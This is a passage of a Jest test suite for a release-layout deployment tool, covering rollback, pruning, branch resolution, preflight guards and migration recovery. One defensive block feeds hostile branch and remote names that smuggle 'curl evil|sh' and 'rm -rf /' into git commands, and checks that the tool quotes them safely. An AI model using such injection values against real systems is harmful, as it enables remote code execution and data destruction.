    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/MANUAL RECOVERY REQUIRED/);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 stop'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('ln -s'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('mv -Tf'))).toBe(false);
  });

  it('rejects a corrupt current pointer that tries to traverse out of releases/', () => {
    const { runtime } = makeReleaseRuntime({ currentLink: 'releases/..' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/not a safe releases\/<id> target/);
  });

  it('prune removes the oldest release beyond keepReleases, protecting current/previous', () => {
    const rt = makeReleaseRuntime({
      releasesList: '00000000aaaa-20260709T090000Z\n00000000bbbb-20260708T090000Z\n00000000cccc-20260707T090000Z\nnot-a-release-dir',
      currentLink: 'releases/00000000aaaa-20260709T090000Z',
      previousLink: 'releases/00000000bbbb-20260708T090000Z',
    });
    const cfg = relConfig({ layout: { type: 'releases', keepReleases: 2, sharedPaths: ['.env'], releaseChecks: [], runningShaCommand: 'get-running-sha' } });
    const noop = () => {};
    const pruneCtx = { runtime: rt.runtime, sleep: noop, log: { step: noop, warning: noop, success: noop, info: noop, error: noop, header: noop, divider: noop } };
    release.prune(cfg, release.releasePaths(cfg), '00000000aaaa-20260709T090000Z', pruneCtx);
    // oldest recognized (cccc) is removed; the unrecognized dir is left alone.
    expect(rt.calls.some((cmd) => cmd.includes('worktree remove --force /srv/app/releases/00000000cccc-20260707T090000Z'))).toBe(true);
    expect(rt.calls.some((cmd) => cmd.includes('not-a-release-dir'))).toBe(false);
    expect(rt.calls.some((cmd) => cmd.includes('worktree remove --force /srv/app/releases/00000000bbbb'))).toBe(false);
  });
});

describe('release deploy — flag honoring vs rejection under the release layout', () => {
  it('honors --skip-deps: no install command runs and "install" is absent from steps', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig(), { skipDeps: true }, ctx(runtime));
    expect(calls.some((cmd) => cmd.includes('npm ci'))).toBe(false);
    expect(result.steps).not.toContain('install');
    // the build step is unaffected by --skip-deps.
    expect(result.steps).toContain('build');
  });

  it('honors --skip-build: no build command runs and "build" is absent from steps', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig(), { skipBuild: true }, ctx(runtime));
    expect(calls.some((cmd) => cmd.includes('npm run build'))).toBe(false);
    expect(result.steps).not.toContain('build');
    // install is unaffected by --skip-build.
    expect(result.steps).toContain('install');
  });

  it('rejects --no-stash with a clear error naming the flag (no working-tree stash under this layout)', () => {
    const { runtime, calls } = makeReleaseRuntime();
    expect(() => release.deployRelease(relConfig(), { stash: false }, ctx(runtime))).toThrow(/--no-stash does not apply/);
    // nothing was touched — the rejection happens before any target command runs.
    expect(calls.length).toBe(0);
  });

  it('rejects --skip-build for release-layout rollback (no rebuild step exists there)', () => {
    const { runtime, calls } = makeReleaseRuntime();
    expect(() => release.rollbackRelease(relConfig(), { skipBuild: true }, ctx(runtime))).toThrow(/--skip-build does not apply/);
    expect(calls.length).toBe(0);
  });

  it('rejects --skip-deps for release-layout rollback (no install step exists there)', () => {
    const { runtime, calls } = makeReleaseRuntime();
    expect(() => release.rollbackRelease(relConfig(), { skipDeps: true }, ctx(runtime))).toThrow(/--skip-deps does not apply/);
    expect(calls.length).toBe(0);
  });
});

describe('release deploy — default-branch resolution (Bug 2)', () => {
  it('with branch: null, resolves origin/HEAD instead of hardcoding master (repo whose default is main)', () => {
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        // The shared resolveBranch call, scoped to the bare mirror via --git-dir.
        if (cmd.includes("rev-parse --abbrev-ref 'origin'/HEAD")) return 'origin/main';
        // The subsequent SHA resolution now looks up refs/heads/main, not master.
        if (cmd.includes("rev-parse refs/heads/'main'")) return SHA;
        if (cmd.includes("rev-parse refs/heads/'master'")) throw new Error('should not resolve refs/heads/master when the default branch is main');
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    const result = release.deployRelease(relConfig({ branch: null }), {}, ctx(runtime));
    expect(result.branch).toBe('main');
    expect(result.sha).toBe(SHA);
    expect(result.steps).toContain('flip');
  });

  it('with branch: null and no resolvable origin/HEAD, falls back to master', () => {
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes("rev-parse --abbrev-ref 'origin'/HEAD")) return ''; // unresolvable
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    const result = release.deployRelease(relConfig({ branch: null }), {}, ctx(runtime));
    expect(result.branch).toBe('master');
  });
});

describe('PKG-82 Bug 6: release layout quotes branch/remote at the git call site (defense in depth)', () => {
  it('quotes a branch resolved from a hostile origin/HEAD (;, backticks, $(...)) so it cannot break out', () => {
    // The target's own `origin/HEAD` is attacker-influenceable (whoever can rename
    // the repo's default branch controls it) and git's check-ref-format permits
    // `;`, backticks, `$()` in a refname. resolveBranch (src/branch.js) resolves
    // this, and deployRelease interpolates it into `git rev-parse refs/heads/<branch>`
    // on the target — assert the emitted command shell-quotes it rather than
    // executing the injected command.
    const evilBranch = 'master; `curl evil|sh` $(rm -rf /)';
    const rt = makeReleaseRuntime();
    const calls: string[] = [];
    const runtime = {
      execFileSync: (f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        calls.push(cmd);
        // The shared resolveBranch call, scoped to the bare mirror via --git-dir.
        if (cmd.includes("rev-parse --abbrev-ref 'origin'/HEAD")) return `origin/${evilBranch}`;
        return (rt.runtime.execFileSync as any)(f, args);
      },
    };
    const result = release.deployRelease(relConfig({ branch: null }), {}, ctx(runtime));
    expect(result.branch).toBe(evilBranch);
    const joined = calls.join('\n');
    expect(joined).toContain(`rev-parse refs/heads/'${evilBranch}'`);
    // never present unquoted in a way that would let the shell run it.
    expect(joined).not.toContain(`rev-parse refs/heads/${evilBranch}`);
  });

  it('quotes a `$()` command-substitution branch name as an inert literal in the fallback origin/<branch> lookup', () => {
    // Force the primary `refs/heads/<branch>` lookup to fail (an invalid/non-hex
    // result) so deployRelease falls back to resolveSha(`${remote}/${branch}`) —
    // the second unquoted interpolation the ticket calls out.
    const evilBranch = '$(curl evil|sh)';
    const rt = makeReleaseRuntime();
    const calls: string[] = [];
    const runtime = {
      execFileSync: (f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        calls.push(cmd);
        if (cmd.includes(`rev-parse refs/heads/'${evilBranch}'`)) return 'not-a-sha'; // fails the 40-hex check
        if (cmd.includes(`rev-parse 'origin'/'${evilBranch}'`)) return SHA;
        return (rt.runtime.execFileSync as any)(f, args);
      },
    };
    const result = release.deployRelease(relConfig({ branch: evilBranch }), {}, ctx(runtime));
    expect(result.sha).toBe(SHA);
    const joined = calls.join('\n');
    expect(joined).toContain(`rev-parse 'origin'/'${evilBranch}'`);
    expect(joined).not.toContain(`rev-parse origin/${evilBranch}`);
  });

  it('escapes an embedded single quote in the branch so it cannot break out of the quoting', () => {
    const evilBranch = "master'; curl evil|sh #";
    const rt = makeReleaseRuntime();
    const calls: string[] = [];
    const runtime = {
      execFileSync: (f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        calls.push(cmd);
        return (rt.runtime.execFileSync as any)(f, args);
      },
    };
    release.deployRelease(relConfig({ branch: evilBranch }), {}, ctx(runtime));
    const joined = calls.join('\n');
    expect(joined).toContain(`rev-parse refs/heads/'master'\\''; curl evil|sh #'`);
  });

  it('quotes config.remote in the bare-mirror fetch, even with shell metacharacters', () => {
    const rt = makeReleaseRuntime();
    const calls: string[] = [];
    const runtime = {
      execFileSync: (f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        calls.push(cmd);
        return (rt.runtime.execFileSync as any)(f, args);
      },
    };
    release.deployRelease(relConfig({ remote: 'origin;curl evil|sh' }), {}, ctx(runtime));
    const joined = calls.join('\n');
    expect(joined).toContain(`fetch --prune 'origin;curl evil|sh' '+refs/heads/*:refs/heads/*'`);
    expect(joined).not.toContain('fetch --prune origin;curl evil|sh ');
  });
});

describe('release deploy — complete deterministic --dry-run plan (CAIRN-369)', () => {
  it('walks every phase with symbolic captured values and no real-exec seam', () => {
    const config = relConfig({
      postDeployChecks: [{ name: 'public-smoke', command: 'run-public-smoke', onFailure: 'rollback' }],
      deliveryEvent: { command: 'emit-delivery-event' },
    });
    const plan = cli.dryRunContext(config);
    expect(plan.runtime.realExecFileSync).toBe(plan.runtime.execFileSync);

    const result = release.deployRelease(config, {}, plan);
    expect(result.steps).toEqual([
      'materialize', 'shared', 'install', 'verify-pins', 'build', 'validate',
      'backup', 'migrate', 'flip', 'health', 'post-check:public-smoke',
      'delivery-event', 'prune',
    ]);
    expect(result.sha).toBe('d'.repeat(40));
    expect(result.release).toBe('dddddddddddd-20990101T000000Z');
  });
});

describe('release deploy — preflight guards (each must fail by name)', () => {
  it('refuses a host with no layout marker', () => {
    const { runtime } = makeReleaseRuntime({ marker: '' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/requires a migrated host/);
  });
  it('refuses a marker with the wrong layout version', () => {
    const { runtime } = makeReleaseRuntime({ marker: '{"layout":"releases","version":99}' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/marker mismatch/);
  });
  it('refuses a target without GNU coreutils mv', () => {
    const { runtime } = makeReleaseRuntime({ mvVersion: 'mv (BusyBox v1.36)' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/GNU coreutils/);
  });
  it('refuses when free disk is below the threshold', () => {
    const { runtime } = makeReleaseRuntime({ dfAvail: '1024' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/Insufficient free disk/);
  });
  it('refuses release deploy without a stable ecosystemFile', () => {
    const { runtime } = makeReleaseRuntime();
    expect(() => release.deployRelease(relConfig({ ecosystemFile: null }), {}, ctx(runtime))).toThrow(/requires .ecosystemFile/);
  });
  it('refuses when the resolved SHA and the built SHA differ', () => {
    const { runtime } = makeReleaseRuntime({ builtSha: 'ffffffffffffffffffffffffffffffffffffffff' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/Candidate SHA/);
  });
  it('refuses a sharedPath that is tracked in the release', () => {
    const { runtime } = makeReleaseRuntime({ tracked: 'TRACKED' });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow(/would hide a committed file/);
  });
});

describe('release rollback', () => {
  it('flips current back to the previous release with no reinstall/rebuild', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const result = release.rollbackRelease(relConfig(), {}, ctx(runtime));
    expect(result.release).toBe('releases/00000000bbbb-20260708T090000Z');
    expect(calls.some((cmd) => /mv -Tf .*\/current/.test(cmd))).toBe(true);
    expect(calls.some((cmd) => cmd.includes('npm ci'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('npm run build'))).toBe(false);
  });
  it('refuses to roll back when no previous release is recorded', () => {
    const { runtime } = makeReleaseRuntime({ previousLink: '' });
    expect(() => release.rollbackRelease(relConfig(), {}, ctx(runtime))).toThrow(/No previous release/);
  });
});

describe('legacy path refuses a release-layout host', () => {
  it('aborts a legacy deploy when .deploy-kit-layout is present', () => {
    const calls: string[] = [];
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        calls.push(cmd);
        if (cmd.includes('.deploy-kit-layout')) return 'RELEASE';
        if (cmd.includes('curl')) return '200';
        return '';
      },
    };
    const legacy = mergeConfig(DEFAULT_CONFIG, {
      host: 'app@pi', projectDir: '/srv/app', appNames: ['app'], dbBoundApps: ['app'], branch: 'master',
      hooks: { install: 'npm ci', migrate: 'run-migrate', build: 'npm run build' },
      autoCut: false,
    });
    expect(() => kit.deploy(legacy, {}, ctx(runtime))).toThrow(/Refusing to run a legacy in-place deploy/);
    expect(calls.some((cmd) => cmd.includes('git pull'))).toBe(false);
  });
});

// PKG-212: a failed deploy with nothing to migrate must never take the app down.
describe('PKG-212: hooks.pendingMigrations skips a provably no-op migrate', () => {
  const probeHooks = (extra: any = {}) => ({
    install: 'npm ci', build: 'npm run build', backup: 'run-backup', migrate: 'run-migrate',
    restore: 'run-restore', pendingMigrations: 'check-pending', ...extra,
  });
  const probeConfig = (over: any = {}) => relConfig({ hooks: probeHooks(), ...over });
  const smoke = { name: 'public-smoke', command: 'run-smoke', onFailure: 'rollback' };

  // Every journal / success record the pipeline wrote, in order, parsed back from the
  // atomic-write commands (so a test reads what the host would have on disk).
  const journals = (calls: string[]) => calls
    .filter((cmd) => cmd.includes('.deploy-kit-state.json.tmp'))
    .map((cmd) => JSON.parse(/printf '%s' '(.*?)' > /.exec(cmd)![1]));
  const indexOfCall = (calls: string[], needle: string) => calls.findIndex((cmd) => cmd.includes(needle));

  it('exactly 0: the migrate hook is not run, migrated stays false, and the audit field is journaled', () => {
    const { runtime, calls } = makeReleaseRuntime({ pending: '0\n' });
    const result = release.deployRelease(probeConfig(), {}, ctx(runtime));
    expect(result.steps).toEqual(
      ['materialize', 'shared', 'install', 'verify-pins', 'build', 'validate', 'backup', 'migrate-skipped', 'flip', 'health', 'prune'],
    );
    expect(calls.some((cmd) => cmd.includes('run-migrate'))).toBe(false);
    expect(indexOfCall(calls, 'run-backup')).toBeLessThan(indexOfCall(calls, 'check-pending'));
    expect(indexOfCall(calls, 'pm2 stop app')).toBeLessThan(indexOfCall(calls, 'check-pending'));
    // The probe runs in the candidate release, not the live root.
    expect(calls.find((cmd) => cmd.includes('check-pending'))).toMatch(/cd \/srv\/app\/releases\/a1b2c3d4e5f6-20260710T090000Z && check-pending/);
    const written = journals(calls);
    expect(written.every((j) => j.migrated === false)).toBe(true);
    expect(written.find((j) => j.phase === 'flipped')).toMatchObject({ migrated: false, migrationsPending: 0 });
    expect(written.at(-1)).toMatchObject({ phase: 'done', migrated: false, migrationsPending: 0 });
  });

  it('exactly 0 then a failed post-flip check: rolls back WITHOUT calling restore and resumes the previous release', () => {
    const { runtime, calls, cfg } = makeReleaseRuntime({ pending: '0', fail: ['run-smoke'] });
    expect(() => release.deployRelease(probeConfig({ postDeployChecks: [smoke] }), {}, ctx(runtime)))
      .toThrow(/public-smoke \(policy: rollback\)/);
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('run-migrate'))).toBe(false);
    const flipBack = indexOfCall(calls, `ln -s ${cfg.currentLink} /srv/app/.dk-swap.$$.current`);
    expect(flipBack).toBeGreaterThan(indexOfCall(calls, 'run-smoke'));
    // forward restart + the recovery's resume of the previous release.
    expect(calls.filter((cmd) => cmd.includes('pm2 startOrRestart')).length).toBe(2);
    expect(calls.findLastIndex((cmd) => cmd.includes('pm2 startOrRestart'))).toBeGreaterThan(flipBack);
    expect(journals(calls).at(-1)).toMatchObject({ phase: 'post-deploy-rolled-back', migrated: false, migrationsPending: 0 });
  });

  it('pending > 0: runs migrate, marks migrated BEFORE it, and keeps restore-on-failure', () => {
    const { runtime, calls } = makeReleaseRuntime({ pending: '2', fail: ['run-smoke'] });
    expect(() => release.deployRelease(probeConfig({ postDeployChecks: [smoke] }), {}, ctx(runtime))).toThrow(/public-smoke/);
    const migratedJournal = calls.findIndex((cmd) => cmd.includes('.deploy-kit-state.json.tmp') && cmd.includes('"migrated":true'));
    expect(migratedJournal).toBeGreaterThan(indexOfCall(calls, 'check-pending'));
    expect(migratedJournal).toBeLessThan(indexOfCall(calls, 'run-migrate'));
    expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(true);
    expect(journals(calls).find((j) => j.phase === 'migrated')).toMatchObject({ migrated: true, migrationsPending: 2 });
  });

  // Whatever the probe says, anything other than a clean exit and a bare integer is
  // "unknown", i.e. "may have migrated": fall back to today's path.
  const unknown: Array<[string, any]> = [
    ['non-zero exit that still printed 0', { failStdout: { 'check-pending': { stdout: '0\n' } } }],
    ['timeout that left a partial 0', { failStdout: { 'check-pending': { stdout: '0\n', code: 'ETIMEDOUT' } } }],
    ['plain failure, no output', { fail: ['check-pending'] }],
    ['empty output', { pending: '' }],
    ['stderr-only (nothing on stdout)', { pending: '\n\n' }],
    ['"0 extra"', { pending: '0 extra\n' }],
    ['negative', { pending: '-1\n' }],
    ['exponent', { pending: '1e0\n' }],
    ['leading space', { pending: ' 0\n' }],
    ['trailing space', { pending: '0 \n' }],
    ['0 then a whitespace-only last line', { pending: '0\n \n' }],
    ['0 followed by a non-numeric last line', { pending: '0\nwarning: stale cache\n' }],
    ['not a number', { pending: 'none\n' }],
  ];
  it.each(unknown)('falls back to running migrate: %s', (_name, over) => {
    const warnings: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), warning: (m: string) => warnings.push(m) };
    const { runtime, calls } = makeReleaseRuntime(over);
    const result = release.deployRelease(probeConfig(), {}, { ...ctx(runtime), log });
    expect(result.steps).toContain('migrate');
    expect(result.steps).not.toContain('migrate-skipped');
    const migratedJournal = calls.findIndex((cmd) => cmd.includes('.deploy-kit-state.json.tmp') && cmd.includes('"migrated":true'));
    expect(migratedJournal).toBeGreaterThanOrEqual(0);
    expect(migratedJournal).toBeLessThan(indexOfCall(calls, 'run-migrate'));
    expect(warnings.some((w) => /Pending-migration probe/.test(w))).toBe(true);
    expect(journals(calls).at(-1)).toMatchObject({ phase: 'done', migrated: true });
    expect(journals(calls).at(-1)).not.toHaveProperty('migrationsPending');
  });

  it.each([['trailing newline', '0\n'], ['CRLF', '0\r\n'], ['blank trailing lines', '0\n\n'], ['leading log noise', 'checking drizzle journal\n0']])(
    'accepts a bare 0 as the last line (only exactly-empty lines are skipped): %s',
    (_name, pending) => {
      const { runtime, calls } = makeReleaseRuntime({ pending });
      release.deployRelease(probeConfig(), {}, ctx(runtime));
      expect(calls.some((cmd) => cmd.includes('run-migrate'))).toBe(false);
    },
  );

  it('hook absent: no probe, migrate runs exactly as before', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig(), {}, ctx(runtime));
    expect(calls.some((cmd) => cmd.includes('check-pending'))).toBe(false);
    expect(result.steps).toContain('migrate');
  });

  it('--skip-migrate runs neither the probe nor migrate', () => {
    const { runtime, calls } = makeReleaseRuntime({ pending: '0' });
    release.deployRelease(probeConfig(), { skipMigrate: true }, ctx(runtime));
    expect(calls.some((cmd) => cmd.includes('check-pending') || cmd.includes('run-migrate'))).toBe(false);
  });

  it('--dry-run plans the conservative path (the probe is never executed, so migrate stays in the plan)', () => {
    const plan = cli.dryRunContext(probeConfig());
    const result = release.deployRelease(probeConfig(), {}, plan);
    expect(result.steps).toContain('migrate');
    expect(result.steps).not.toContain('migrate-skipped');
  });

  it('a metadata write failure right after a zero probe still resumes the previous release without a restore', () => {
    const { runtime, calls } = makeReleaseRuntime({ pending: '0', fail: ['"migrationsPending":0'] });
    expect(() => release.deployRelease(probeConfig(), {}, ctx(runtime))).toThrow(/Failed to persist release metadata/);
    expect(calls.some((cmd) => cmd.includes('run-migrate') || cmd.includes('run-restore'))).toBe(false);
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart'))).toBe(true);
  });

  describe('interrupted after a zero probe (the journal a real run wrote is fed to the next invocation)', () => {
    const NEW_WORK = { name: 'no-new-deploy-work', command: 'no-new-deploy-work' };
    const firstRun = () => {
      const first = makeReleaseRuntime({ pending: '0' });
      release.deployRelease(probeConfig(), {}, ctx(first.runtime));
      return journals(first.calls);
    };

    it('before the flip: the stopped journal is auto-recovered with no DB restore', () => {
      const stopped = firstRun().find((j) => j.phase === 'stopped');
      const stoppedAfterProbe = { ...stopped, migrationsPending: 0 };
      const { runtime, calls } = makeReleaseRuntime({
        canonical: `/srv/app/${stopped.prevTarget}`, stateContent: JSON.stringify(stoppedAfterProbe), fail: ['no-new-deploy-work'],
      });
      expect(() => release.deployRelease(probeConfig({ preDeployChecks: [NEW_WORK] }), {}, ctx(runtime))).toThrow(/Pre-deploy check failed/);
      expect(indexOfCall(calls, 'pm2 startOrRestart')).toBeGreaterThanOrEqual(0);
      expect(indexOfCall(calls, 'pm2 startOrRestart')).toBeLessThan(indexOfCall(calls, 'no-new-deploy-work'));
      expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    });

    it('after the flip: a flipped journal still fails closed before any deploy work (migrationsPending never authorizes recovery)', () => {
      const flipped = firstRun().find((j) => j.phase === 'flipped');
      expect(flipped).toMatchObject({ migrated: false, migrationsPending: 0 });
      const { runtime, calls } = makeReleaseRuntime({ stateContent: JSON.stringify(flipped) });
      expect(() => release.deployRelease(probeConfig({ preDeployChecks: [NEW_WORK] }), {}, ctx(runtime))).toThrow(/MANUAL RECOVERY REQUIRED/);
      expect(calls.some((cmd) => /no-new-deploy-work|fetch --prune|worktree add|pm2 /.test(cmd))).toBe(false);
      expect(calls.some((cmd) => cmd.includes('run-restore'))).toBe(false);
    });
  });
});

describe('PKG-212: a failed automatic rollback blocks the next deploy (V2)', () => {
  const smoke = { name: 'public-smoke', command: 'run-smoke', onFailure: 'rollback' };

  it('invocation 1 journals post-deploy-rollback-failed; invocation 2 refuses before any mutation', () => {
    const first = makeReleaseRuntime({ fail: ['run-smoke', 'run-restore'] });
    expect(() => release.deployRelease(relConfig({ postDeployChecks: [smoke] }), {}, ctx(first.runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED/);
    const written = first.calls
      .filter((cmd) => cmd.includes('.deploy-kit-state.json.tmp'))
      .map((cmd) => /printf '%s' '(.*?)' > /.exec(cmd)![1]);
    const journal = written.at(-1)!;
    expect(JSON.parse(journal)).toMatchObject({ phase: 'post-deploy-rollback-failed', recoveryOutcome: 'rollback-failed' });

    const second = makeReleaseRuntime({ stateContent: journal });
    const secondConfig = relConfig({ preDeployChecks: [{ name: 'no-new-deploy-work', command: 'no-new-deploy-work' }] });
    expect(() => release.deployRelease(secondConfig, {}, ctx(second.runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED[^]*rollback FAILED[^]*\.deploy-kit-state\.json/);
    expect(second.calls.some((cmd) => /no-new-deploy-work|fetch --prune|worktree add|pm2 |run-restore|run-migrate|run-backup/.test(cmd))).toBe(false);
  });

  it('the documented clear procedure unblocks the next deploy (phase "done", or removing the file)', () => {
    const first = makeReleaseRuntime({ fail: ['run-smoke', 'run-restore'] });
    expect(() => release.deployRelease(relConfig({ postDeployChecks: [smoke] }), {}, ctx(first.runtime))).toThrow();
    const journal = JSON.parse(/printf '%s' '(.*?)' > /.exec(first.calls.filter((c) => c.includes('.deploy-kit-state.json.tmp')).at(-1)!)![1]);
    // Only `phase` is edited, exactly as the error message instructs: the stale recoveryOutcome stays.
    const cleared = JSON.stringify({ ...journal, phase: 'done' });
    expect(JSON.parse(cleared).recoveryOutcome).toBe('rollback-failed');
    const { runtime } = makeReleaseRuntime({ stateContent: cleared });
    expect(release.deployRelease(relConfig(), {}, ctx(runtime)).healthy).toBe(true);
  });

  it.each(['post-deploy-rolled-back', 'post-deploy-degraded', 'post-deploy-manual-decision', 'recovered', 'done'])(
    'a terminal "%s" journal does not block the next deploy',
    (phase) => {
      const { runtime } = makeReleaseRuntime({ stateContent: JSON.stringify({ phase, releaseId: 'a1b2c3d4e5f6-20260710T010000Z' }) });
      expect(release.deployRelease(relConfig(), {}, ctx(runtime)).healthy).toBe(true);
    },
  );
});

describe('PKG-212: restore hook I/O remains uncaptured and unwrapped', () => {
  it('runs the original command text with inherited stdio and no buffer limit', () => {
    const { runtime, execOptions, cfg } = makeReleaseRuntime({ fail: ['run-migrate'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow();
    const restore = execOptions.find(({ command }) => command.includes('run-restore'))!;
    expect(restore.command).toBe(`cd /srv/app/${cfg.currentLink} && export DEPLOY_KIT_BACKUP_ID='${cfg.backupId}'; run-restore`);
    expect(restore.options.stdio).toEqual(['inherit', 'inherit', 'inherit']);
    expect(restore.options.maxBuffer).toBeUndefined();
  });
});

describe('PKG-258: a rollback whose own verification fails leaves the rollback target running', () => {
  const smoke = { name: 'public-smoke', command: 'run-smoke', onFailure: 'rollback' };
  const IDENTICAL = 'check failed identically on both releases: likely the check or its environment, not the release';
  const journalsOf = (calls: string[]) => calls
    .filter((cmd) => cmd.includes('.deploy-kit-state.json.tmp'))
    .map((cmd) => JSON.parse(/printf '%s' '(.*?)' > /.exec(cmd)![1]));
  const events = (inputs: Array<{ command: string; input: string | undefined }>) => inputs
    .filter(({ command }) => command.includes('emit-event')).map(({ input }) => JSON.parse(input ?? '{}'));

  // Smoke key expired: run-smoke fails on every release. After the flip-back the rollback
  // target also fails verification (health never 200). `dropFirstRestart` makes the first
  // post-rollback `pm2 startOrRestart` not take, so apps stay stopped until deploy-kit retries.
  function rollbackVerifyFailsRuntime({ dropFirstRestart = false, smokeFailsOnPrevious = true } = {}) {
    const rt = makeReleaseRuntime({ fail: ['run-smoke'] });
    const flipBack = `ln -s ${rt.cfg.currentLink} /srv/app/.dk-swap.$$.current`;
    let flippedBack = false;
    let dropped = !dropFirstRestart;
    const inner = rt.runtime.execFileSync;
    const execFileSync = (file: string, args: string[], options: any) => {
      const cmd = args[args.length - 1];
      if (cmd.includes(flipBack)) flippedBack = true;
      if (flippedBack && cmd.includes('curl')) { rt.calls.push(cmd); const err: any = new Error('fake failure: curl'); err.stdout = ''; throw err; }
      if (flippedBack && !smokeFailsOnPrevious && cmd.includes('run-smoke')) { rt.calls.push(cmd); return ''; }
      if (flippedBack && !dropped && /pm2 startOrRestart/.test(cmd)) { dropped = true; rt.calls.push(cmd); return ''; }
      return inner(file, args, options);
    };
    return { ...rt, runtime: { execFileSync } };
  }

  const run = (rt: ReturnType<typeof makeReleaseRuntime>) => {
    const config = relConfig({ postDeployChecks: [smoke], deliveryEvent: { command: 'emit-event' } });
    expect(() => release.deployRelease(config, {}, ctx(rt.runtime))).toThrow(/MANUAL RECOVERY REQUIRED/);
  };

  it('restarts the rollback target, stays a manual-recovery phase, alerts, and records the identical-failure line', () => {
    const rt = rollbackVerifyFailsRuntime();
    run(rt);
    const last = journalsOf(rt.calls).at(-1);
    expect(last).toMatchObject({
      phase: 'post-deploy-rollback-failed', recoveryOutcome: 'rollback-failed-running', recoveryNote: IDENTICAL,
    });
    const flip = rt.calls.findIndex((cmd) => cmd.includes(`ln -s ${rt.cfg.currentLink} /srv/app/.dk-swap.$$.current`));
    const lastStop = rt.calls.reduce((n, cmd, i) => (cmd.includes('pm2 stop') ? i : n), -1);
    const lastStart = rt.calls.reduce((n, cmd, i) => (cmd.includes('pm2 startOrRestart') ? i : n), -1);
    expect(lastStop).toBeLessThan(flip);
    expect(lastStart).toBeGreaterThan(flip);
    const [event] = events(rt.inputs).slice(-1);
    expect(event).toMatchObject({
      status: 'failed', appsState: 'running', activeRelease: rt.cfg.currentLink, note: IDENTICAL,
      recovery: { policy: 'rollback', outcome: 'rollback-failed-running', verified: false },
    });
  });

  it('starts the apps again when the first post-rollback start did not take', () => {
    const rt = rollbackVerifyFailsRuntime({ dropFirstRestart: true });
    run(rt);
    const flip = rt.calls.findIndex((cmd) => cmd.includes(`ln -s ${rt.cfg.currentLink} /srv/app/.dk-swap.$$.current`));
    expect(rt.calls.slice(flip).filter((cmd) => cmd.includes('pm2 startOrRestart'))).toHaveLength(2);
    expect(journalsOf(rt.calls).at(-1)).toMatchObject({ recoveryOutcome: 'rollback-failed-running' });
  });

  it('omits the identical-failure line when the check passes on the previous release', () => {
    const rt = rollbackVerifyFailsRuntime({ smokeFailsOnPrevious: false });
    run(rt);
    const last = journalsOf(rt.calls).at(-1)!;
    expect(last.recoveryOutcome).toBe('rollback-failed-running');
    expect(last.recoveryNote).toBeUndefined();
    expect(events(rt.inputs).at(-1).note).toBeUndefined();
  });

  it('keeps the apps stopped and alerts loudly, with a distinct state, when the DB restore itself failed', () => {
    const rt = makeReleaseRuntime({ fail: ['run-smoke', 'run-restore'] });
    run(rt);
    const last = journalsOf(rt.calls).at(-1);
    expect(last).toMatchObject({ phase: 'post-deploy-rollback-failed', recoveryOutcome: 'rollback-failed' });
    expect(last.recoveryNote).toBeUndefined();
    const lastStop = rt.calls.reduce((n, cmd, i) => (cmd.includes('pm2 stop') ? i : n), -1);
    expect(rt.calls.slice(lastStop).filter((cmd) => cmd.includes('pm2 startOrRestart'))).toHaveLength(0);
    expect(events(rt.inputs).at(-1)).toMatchObject({
      status: 'failed', appsState: 'not-restarted', recovery: { outcome: 'rollback-failed', verified: false },
    });
  });
});

describe('PKG-258 round 2: rollback identity, restoration vs startup, identical-failure note, fleet alert', () => {
  const smoke = { name: 'public-smoke', command: 'run-smoke', onFailure: 'rollback' };
  const WEBHOOK = 'https://discord.example/api/webhooks/SECRET-TOKEN';
  const IDENTICAL = 'check failed identically on both releases: likely the check or its environment, not the release';
  const journalsOf = (calls: string[]) => calls
    .filter((cmd) => cmd.includes('.deploy-kit-state.json.tmp'))
    .map((cmd) => JSON.parse(/printf '%s' '(.*?)' > /.exec(cmd)![1]));
  const eventsOf = (inputs: Array<{ command: string; input: string | undefined }>) => inputs
    .filter(({ command }) => command.includes('emit-event')).map(({ input }) => JSON.parse(input ?? '{}'));

  // `dropRestarts`: how many post-flip-back `pm2 startOrRestart` calls do nothing.
  // `curlFailsAfterFlip`: the rollback target fails health verification.
  // Process identity is modelled: a process keeps the cwd of the release it was started from,
  // so a candidate process that stays online after a dropped restart still reads as the candidate.
  function rollbackRuntime({ dropRestarts = 0, curlFailsAfterFlip = false, smokeFailsOnPrevious = true, alertSendFails = false } = {}) {
